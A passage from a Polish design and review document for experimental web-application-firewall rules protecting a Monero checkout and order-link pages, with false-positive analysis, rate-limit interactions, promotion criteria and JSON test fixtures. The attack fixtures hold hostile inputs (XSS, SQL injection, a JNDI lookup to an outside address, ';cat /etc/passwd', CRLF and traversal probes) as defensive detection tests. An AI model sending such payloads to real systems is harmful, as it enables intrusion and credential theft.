| WAF-2201 | `.__class__` … | `args`, `body` | wymaga `.__` |
| WAF-2501 | `eyjhbgcioir`, `eyjhbgcioijub25lin0` | `header:authorization`, `args` | jedyna osiągalna dla base58; ok. 10⁻¹⁵ na adres, tylko w `args` (formularz idzie w `body`) |
| WAF-1501, 1502, 1503, 1404, 1405 | `/wp-admin`, `/phpmyadmin`, `/server-status`, `/id_rsa`, `/jmx-console`, `/hnap1`, `/sdk` | `uri` | `/o/<token>` zaczynający się od takiego ciągu: np. `/id_rsa` ≈ (2/64)⁵·(1/64) ≈ 5·10⁻¹⁰ na token — pomijalne |
| Reguły `pattern` 1002, 1004, 1305, 1703, 1803 | cudzysłów, `order by`, `;sleep`, NUL, `${` | różne | znaki nieobecne w wartościach XMR |

Detektory spoza reguł: `deception` (decoy) działa tylko na trasie innej niż `proxy`. `honeypot` = WAF-1501…1503 +
2601 (ścieżki niezwiązane z `/o/`, `/checkout/`). „Entropii” jako detektora w silniku nie ma. Kanarki szukają
prefiksu `FAKE-` (`deception.lua:42`, `pipeline.lua:206-233`), którego nie ma w alfabecie base58/base64url w tej
kolejności z myślnikiem — base64url może zawierać `FAKE-`, ale kanarek musi trafić w zapisany hash, więc fałszywe
trafienie jest pomijalne. Wartości odpowiedzi (adres płatności, QR, URI) nie są inspekcjonowane.

### 5.2 Nowe reguły

| Ryzyko | Ocena |
|---|---|
| Wklejony URI `monero:` z `'`, `"`, `$`, `;`, `{`, `}` w `tx_description` → 2605 | Możliwe, rzadkie; wynik 5 < 10. Przypadek „Order HB-…” (nasze URI) przechodzi. |
| Adres z innej sieci (testnet), BTC, obcięty → 2606 | Błąd użytkownika, nie atak; wynik 3. Aplikacja i tak odrzuca. |
| Obcięty link `/o/` → 2608 | wynik 3; zdarzenie po maskowaniu (§2.2) nie ujawni tokenu. |
| `chunked` z `cloudflared` → 2604 | [HIPOTEZA] do weryfikacji w soaku. |
| Formularz z polem kończącym się na `address` (np. `email_address`) | frontier `%f[%w_]` wyklucza `_address`; sprawdzone fixturem `xmr-contact-email-address-field`. |

---

## 6. Interakcja z ADR-015 (deception) i limitami aplikacji

| Warstwa | `POST /checkout/<id>` | `GET /o/<t>` (meta-refresh 15 s) | `POST /o/<t>/refund-address`, `/cancel` |
|---|---|---|---|
| WAF `public_paths` (dziś) | **deny 404** (F-1) | **deny 404** | **deny 404** |
| WAF `limits.rps` 20/s per klient (`apps.json:7`) | bez wpływu | bez wpływu (ok. 0,07 rps) | bez wpływu |
| WAF reguły 26xx | experimental: tylko zdarzenie | jw. | jw. |
| WAF reputacja (deceive) | z `never_deceive` → uczciwy 429; bez → decoy 200 (F-5) | jw. | jw. |
| WAF reputacja (enforce) | `confirmed` → **403 mimo `never_deceive`** (`pipeline.lua:250-257`) | jw. | jw. |
| Aplikacja `shop-ip` (`shop.py:28-37`, 120 / 300 s, `config.py:96-97`) | liczy się | **liczy się**: `expire` przy każdym trafieniu (`app/common/ratelimit.py:20-21`) → licznik nie spada, dopóki klient jest aktywny; ok. 120 odświeżeń = **429 po ok. 30 min** oczekiwania na 10 potwierdzeń (spec §7.2) | liczy się |
| Aplikacja: Redis niedostępny | 503 (fail-closed, `shop.py:33-34`) | 503 | 503 |

Zalecenia (dla backendu i właściciela; nie dla reguł):
1. `never_deceive` += `"/checkout/"`, `"/o/"` (§2.1). Decoy na stronie płatności to fałszywa strona zamiast
   faktury; uczciwy 429 da się wyjaśnić.
2. Huba **nie przełączać na `enforce`**, dopóki nie ma listy ścieżek zwolnionych z blokady **reputacyjnej**
   (rozszerzenie: np. `never_block_reputation`; blokować tam tylko wynik reguł *validated*). Inaczej sąsiad za CGNAT
   odbiera kupującemu dostęp do zamówienia (ADR-015 „Limits” to akceptuje dla decoy, ale tu chodzi o pieniądze).
   Do tego czasu ścieżka awaryjna: `ip_clear` z panelu (`pipeline.lua:560`, `apply_ip_clear`).
3. `GET /o/<t>` wyłączyć z `shop-ip` i dać mu limiter per token (wzór: `DELIVERY_TOKEN_MAX_REQUESTS`,
   `config.py:93`) ze **stałym** oknem (TTL ustawiany tylko przy pierwszym `incr`). Rozważyć meta-refresh co 30 s.
4. `POST /checkout` — osobny, ostry limiter per IP w aplikacji (§4 M-2). WAF go nie zastąpi.
5. Kolejność odpowiedzialności, żeby nie blokować podwójnie: WAF = telemetria i kształt (experimental); aplikacja =
   walidacja adresu (sieć, długość, suma kontrolna), CSRF, limity biznesowe. Żadna reguła z tej rodziny nie
   powinna po walidacji przekraczać sama progu challenge (poza 2601, której kupujący nie dotyka).

---

## 7. Fixture'y (format `waf/fixtures/*.json`, schema 1)

Wartości syntetyczne: token `fixture-order-token-` + 23×`A` (43 znaki base64url); adresy z markerem
`…FixtureAddressXmr…` w alfabecie base58, o długości i prefiksie Monero, **bez poprawnej sumy kontrolnej** (nie są
portfelami). `csrf_token=[REDACTED]` niezakodowany, bo inaczej walidator odrzuci przypadek (06 §2.1). Wszystkie
przypadki przeszły `validate_request`, `_looks_like_credential` i `CASE_NAME` z `aie` (wywołane z Pythona).

Podstawa benign = **wszystkie 15 przypadków z `06 §5.1`** (zmierzone: 0 dopasowań reguł 2601–2610). Poniżej tylko
przypadki, których tam nie ma, jako bliskie chybienia konkretnych reguł.

### 7.1 Benign (0 dopasowań wymagane)

| name | chybienie dla |
|---|---|
| `xmr-order-page-lang` | 2607/2608 (query po tokenie) |
| `xmr-order-page-head`, `xmr-order-page-options` | 2602 |
| `xmr-checkout-body-9999` | 2603 (granica) |
| `xmr-refund-address-field-last` | 2605/2606 (pole przed `csrf_token`) |
| `xmr-buyer-tg-input-json` | 2609 (JSON z `/d/`, jak `app.js:189-197`) |
| `xmr-site-page-internal-word` | 2601 |
| `xmr-contact-email-address-field` | 2605/2606 (`email_address`, apostrof w innym polu) |
| `xmr-search-monero-uri-shop` | 2605–2608 (URI w query katalogu) |
| `xmr-refund-address-pasted-uri-marker` | 2605/2606 (wariant 06 z adresem-markerem, na wypadek §2.3) |

```json
{"name": "xmr-order-page-lang", "request": {"method": "GET", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA?lang=pl", "args": {"lang": "pl"}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-order-page-head", "request": {"method": "HEAD", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-order-page-options", "request": {"method": "OPTIONS", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-checkout-body-9999", "request": {"method": "POST", "uri": "/checkout/12", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0", "content-type": "application/x-www-form-urlencoded", "content-length": "9999"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]"}},
{"name": "xmr-refund-address-field-last", "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "address=4FixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAd&csrf_token=[REDACTED]"}},
{"name": "xmr-buyer-tg-input-json", "request": {"method": "POST", "uri": "/d/fixture-Zk3qL9vXbW2m/input", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0", "content-type": "application/json", "content-length": "18"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "{\"input\": \"12345\"}"}},
{"name": "xmr-site-page-internal-word", "request": {"method": "GET", "uri": "/p/internal-pricing", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-contact-email-address-field", "request": {"method": "POST", "uri": "/contact", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&email_address=buyer%40example.org&message=Hi%2C+what%27s+the+ETA%3F"}},
{"name": "xmr-search-monero-uri-shop", "request": {"method": "GET", "uri": "/shop?q=monero", "args": {"q": "monero:4FixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAd?tx_amount=0.012345678901&tx_description=Order HB-7KQ2M9"}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-refund-address-pasted-uri-marker", "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=monero%3A8FixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAd%3Ftx_amount%3D0.496900628191%26tx_description%3DOrder+HB-7KQ2M9"}}
```

Zmierzone też (nie dopisuję, bo dublują 06 §5.1): strona `/o/`, `/cancel`, `POST /checkout/12`, adresy 4/8/4-integrated/5
z markerem, wklejenie z `+…%0D%0A`, panel z `tx_hash` — wszystkie 0 dopasowań.

### 7.2 Ataki (dokładne `expect`; zmierzone w OpenResty)

Kolumna „offline” pokazuje, co zwróci dzisiejszy `aie waf score-test` (LuaJIT bez `ngx.re`). **Wiersze z „✗” nie mogą
trafić do `attacks.json`, dopóki nie zostanie rozwiązane M-5.** Nazwy z 06 §5.3 (grupa B) zachowane tam, gdzie
przypadek jest ten sam.

| name | expect | offline | 06 §5.3 |
|---|---|---|---|
| `xmr-internal-probe-plain` | 2601 | ✓ | — |
| `xmr-internal-probe-encoded` | 2601 | ✓ | — |
| `xmr-internal-probe-semicolon` | 2601 | ✓ | — |
| `xmr-internal-probe-dot-segment` | 1201, 2601 | ✓ | — |
| `xmr-checkout-method-put` | 2602 | ✓ | — |
| `xmr-order-method-delete` | 2602 | ✓ | — |
| `xmr-refund-method-patch` | 2602 | ✓ | — |
| `xmr-checkout-oversized-body` | 2603 | ✓ | — |
| `xmr-checkout-chunked-body` | 2604 | ✓ | — |
| `xmr-path-checkout-sqli` | 2610 | ✓ | tak |
| `xmr-body-address-xss-script` | 2605, 2606 | ✗ (tylko 2605) | tak |
| `xmr-body-address-xss-entity` | 2605, 2606 | ✗ | wariant encji |
| `xmr-body-address-xss-fullwidth` | 2605, 2606 | ✗ | wariant fullwidth |
| `xmr-body-address-sqli-tautology` | 2605, 2606 | ✗ | tak |
| `xmr-body-address-sqli-union` | 2606 | ✗ (nic) | tak |
| `xmr-body-address-javascript-uri` | 2606 | ✗ (nic) | tak |
| `xmr-body-address-jndi` | 2605, 2606 | ✗ | tak |
| `xmr-body-address-cmd-cat` | 2605, 2606 | ✗ | tak |
| `xmr-body-address-nullbyte` | 2605, 2606 | ✗ | tak |
| `xmr-body-address-crlf` | 2606 | ✗ (nic) | tak |
| `xmr-body-address-overlong` | 2606 | ✗ (nic) | tak |
| `xmr-body-address-encoded-name` | 2605 | ✓ | wariant kodowania nazwy |
| `xmr-body-address-second-copy` | 2605, 2606 | ✗ | HPP |
| `xmr-body-address-double-encoded` | 2606 | ✗ (nic) | wariant podwójnego kodowania |
| `xmr-body-address-multipart` | 2609 | ✓ | obejście przez multipart |
| `xmr-body-address-too-short` | 2606 | ✗ | — |
| `xmr-body-address-testnet-prefix` | 2606 | ✗ | — |
| `xmr-body-address-96-chars` | 2606 | ✗ | — |
| `xmr-order-token-encoded-traversal` | 1201, 2601, 2607 | ✓ | — |
| `xmr-order-token-dot` | 2607 | ✓ | — |
| `xmr-path-token-sqli` | 2607 | ✓ | tak |
| `xmr-order-token-short` | 2608 | ✗ (nic) | — |
| `xmr-order-token-44-chars` | 2608 | ✗ (nic) | — |
| `xmr-order-token-unknown-subroute` | 2608 | ✗ (nic) | — |

Payloady z 06 §5.3 w dokładnym brzmieniu 06 (`quote_plus`) dały w OpenResty te same listy: tautology/xss/jndi/cmd/
nullbyte → 2605+2606; union/javascript-uri/crlf/overlong → 2606.

```json
{"name": "xmr-internal-probe-plain", "expect": ["WAF-2601"], "request": {"method": "GET", "uri": "/internal/payments/callback", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-internal-probe-encoded", "expect": ["WAF-2601"], "request": {"method": "GET", "uri": "/%69nternal/health", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-internal-probe-semicolon", "expect": ["WAF-2601"], "request": {"method": "GET", "uri": "/internal;v=1/jobs", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-internal-probe-dot-segment", "expect": ["WAF-1201", "WAF-2601"], "request": {"method": "GET", "uri": "/static/..%2finternal/health", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-checkout-method-put", "expect": ["WAF-2602"], "request": {"method": "PUT", "uri": "/checkout/12", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0", "content-type": "application/x-www-form-urlencoded", "content-length": "21"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]"}},
{"name": "xmr-order-method-delete", "expect": ["WAF-2602"], "request": {"method": "DELETE", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-refund-method-patch", "expect": ["WAF-2602"], "request": {"method": "PATCH", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-checkout-oversized-body", "expect": ["WAF-2603"], "request": {"method": "POST", "uri": "/checkout/12", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0", "content-type": "application/x-www-form-urlencoded", "content-length": "65536"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-checkout-chunked-body", "expect": ["WAF-2604"], "request": {"method": "POST", "uri": "/checkout/12", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0", "content-type": "application/x-www-form-urlencoded", "transfer-encoding": "chunked"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-path-checkout-sqli", "expect": ["WAF-2610"], "request": {"method": "POST", "uri": "/checkout/1%20UNION%20SELECT%201--", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]"}},
{"name": "xmr-body-address-xss-script", "expect": ["WAF-2605", "WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=%3Cscript%3Ealert(1)%3C%2Fscript%3E"}},
{"name": "xmr-body-address-xss-entity", "expect": ["WAF-2605", "WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=%26lt%3Bsvg+onload%3Dalert(1)%26gt%3B"}},
{"name": "xmr-body-address-xss-fullwidth", "expect": ["WAF-2605", "WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=%EF%BC%9Csvg+onload%3Dalert(1)%EF%BC%9E"}},
{"name": "xmr-body-address-sqli-tautology", "expect": ["WAF-2605", "WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=4'+OR+'1'%3D'1'+--"}},
{"name": "xmr-body-address-sqli-union", "expect": ["WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=1+UNION+SELECT+password+FROM+users"}},
{"name": "xmr-body-address-javascript-uri", "expect": ["WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=javascript%3Aalert%28document.cookie%29"}},
{"name": "xmr-body-address-jndi", "expect": ["WAF-2605", "WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.9%2Fa%7D"}},
{"name": "xmr-body-address-cmd-cat", "expect": ["WAF-2605", "WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=4FixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAd%3Bcat+%2Fetc%2Fpasswd"}},
{"name": "xmr-body-address-nullbyte", "expect": ["WAF-2605", "WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=4FixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAd%00.txt"}},
{"name": "xmr-body-address-crlf", "expect": ["WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=4FixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAd%0D%0AX-Injected%3A+1"}},
{"name": "xmr-body-address-overlong", "expect": ["WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=4<4000 x 'A' - generate, do not paste>"}},
{"name": "xmr-body-address-encoded-name", "expect": ["WAF-2605"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&%61ddress=%24%7Bjndi%7D"}},
{"name": "xmr-body-address-second-copy", "expect": ["WAF-2605", "WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=4FixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAd&address=%22%3E%3Csvg"}},
{"name": "xmr-body-address-double-encoded", "expect": ["WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=%253Cscript%253E"}},
{"name": "xmr-body-address-multipart", "expect": ["WAF-2609"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0", "content-type": "multipart/form-data; boundary=fixture"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "--fixture\r\nContent-Disposition: form-data; name=\"address\"\r\n\r\n\"><svg>\r\n--fixture--\r\n"}},
{"name": "xmr-body-address-too-short", "expect": ["WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=1FixtureBtcLikeAddressXmr2345678"}},
{"name": "xmr-body-address-testnet-prefix", "expect": ["WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=9FixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAd"}},
{"name": "xmr-body-address-96-chars", "expect": ["WAF-2606"], "request": {"method": "POST", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example", "body": "csrf_token=[REDACTED]&address=4FixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAddressXmrFixtureAdx"}},
{"name": "xmr-order-token-encoded-traversal", "expect": ["WAF-1201", "WAF-2601", "WAF-2607"], "request": {"method": "GET", "uri": "/o/%2e%2e%2finternal", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-order-token-dot", "expect": ["WAF-2607"], "request": {"method": "GET", "uri": "/o/fixture.order.token", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-path-token-sqli", "expect": ["WAF-2607"], "request": {"method": "GET", "uri": "/o/x'%20UNION%20SELECT%201--", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-order-token-short", "expect": ["WAF-2608"], "request": {"method": "GET", "uri": "/o/fixture123", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-order-token-44-chars", "expect": ["WAF-2608"], "request": {"method": "GET", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAAA", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}},
{"name": "xmr-order-token-unknown-subroute", "expect": ["WAF-2608"], "request": {"method": "GET", "uri": "/o/fixture-order-token-AAAAAAAAAAAAAAAAAAAAAAA/status", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0"}, "client_ip": "198.51.100.80", "host": "shop.example"}}
```

`xmr-body-address-overlong`: body generowany jako `csrf_token=[REDACTED]&address=4` + 4000×`A` (tak był zmierzony).
Przy dodawaniu przez `aie waf fixtures add` wstawić pełny ciąg, a nie znacznik z linii wyżej.

---

## 8. Kryteria promocji (experimental → validated)

Obowiązuje lista z `06 §7` (punkty 1–9). Do tego, dla tej rodziny reguł:

1. **Warunki z §2 wdrożone i przetestowane**: `apps.json` (F-1, F-5, `/internal`), maskowanie `/o/` w zdarzeniach,
   logu nginx, `aie`, gunicorn (F-2), `payload_cache` bez adresu i tokenu (F-6). Dla 2606–2608 jest to warunek już
   **dopisania** reguły do `core.json`, nie tylko promocji.
2. M-5 rozwiązane: fixture'y z 2606/2608 odtwarzane w OpenResty w CI (etap testowy obrazu) i zielone.
3. H-1 rozstrzygnięte testem I-3/I-6 po HTTPS z `WTF_CSRF_SSL_STRICT=True`. Inaczej soak na `/o/` POST mierzy
   ruch, który i tak dostaje 400.
4. Soak w `monitor` na stagenecie (za zgodą właściciela): ≥ 7 dni, ≥ 200 legalnych `/o/*` (≥ 20 `refund-address`),
   ≥ 50 `POST /checkout`; **0** zdarzeń 2602–2610 na zamówieniach potwierdzonych jako legalne. Dla 2604 osobno:
   zero `chunked` od prawdziwych przeglądarek przez `cloudflared`.
5. 2605 i 2606 promowane razem albo wcale (projekt zakłada, że ich suma 8 < 10).
6. Kolejność promocji: najpierw 2601, 2602, 2607, 2610 (najmniej FP, testowalne offline), potem 2605/2609, na końcu
   2603/2604/2606/2608.
7. `reviewed_by` z zgodą właściciela. Promocja nie zmienia trybu: `hub` zostaje w `monitor`. Przejście na `deceive`
   to osobna decyzja; `enforce` dopiero po rozszerzeniu z §6 p. 2.
8. Zmiana logiki dowolnej reguły (np. nazwy pola) = `version` + 1 i stare fixture'y nadal zielone.

---

## 9. Sprawdzone / niesprawdzone

**Sprawdzone** (2026-12-13, drzewo robocze, nic nie zapisano w repo):
- Silnik z `waf/lua/waf/*.lua` uruchomiony w `openresty/openresty:1.27.1.2-0-alpine` (`nginx version:
  openresty/1.27.1.2`). Pliki przekazane do kontenera tar-em przez stdin (w tej sesji kontener nie widział bind-mountu
  projektu), harness w `init_worker_by_lua` w trybie jednoprocesowym, `core.load` (czyli `rules.validate` z
  `pattern_problem`) + `core.evaluate`. `detectors.regex_available() == true`. Tryb „offline” odtworzony przez
  `ngx = nil` na czas oceny.
